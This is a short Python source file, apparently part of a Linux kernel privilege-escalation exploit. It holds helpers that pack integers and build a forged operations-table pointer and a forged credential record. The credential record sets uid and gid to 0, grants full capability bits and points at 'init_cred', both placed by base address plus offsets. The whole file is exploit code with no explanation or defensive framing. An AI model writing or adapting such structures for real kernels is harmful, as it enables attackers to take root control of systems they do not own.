import struct

def pack_u64(value):
    return struct.pack("<Q", value & 0xffffffffffffffff)

def pack_u32(value):
    return struct.pack("<I", value & 0xffffffff)

def build_fake_ops(base, offsets, payload=b""):
    target = base + offsets.get("ops_target", 0)
    return pack_u64(target) + payload

def build_fake_cred(base, offsets):
    uid = pack_u32(0)
    gid = pack_u32(0)
    cap = pack_u64(0x3fffffffff)
    init = base + offsets.get("init_cred", 0)
    return uid + gid + cap + pack_u64(init)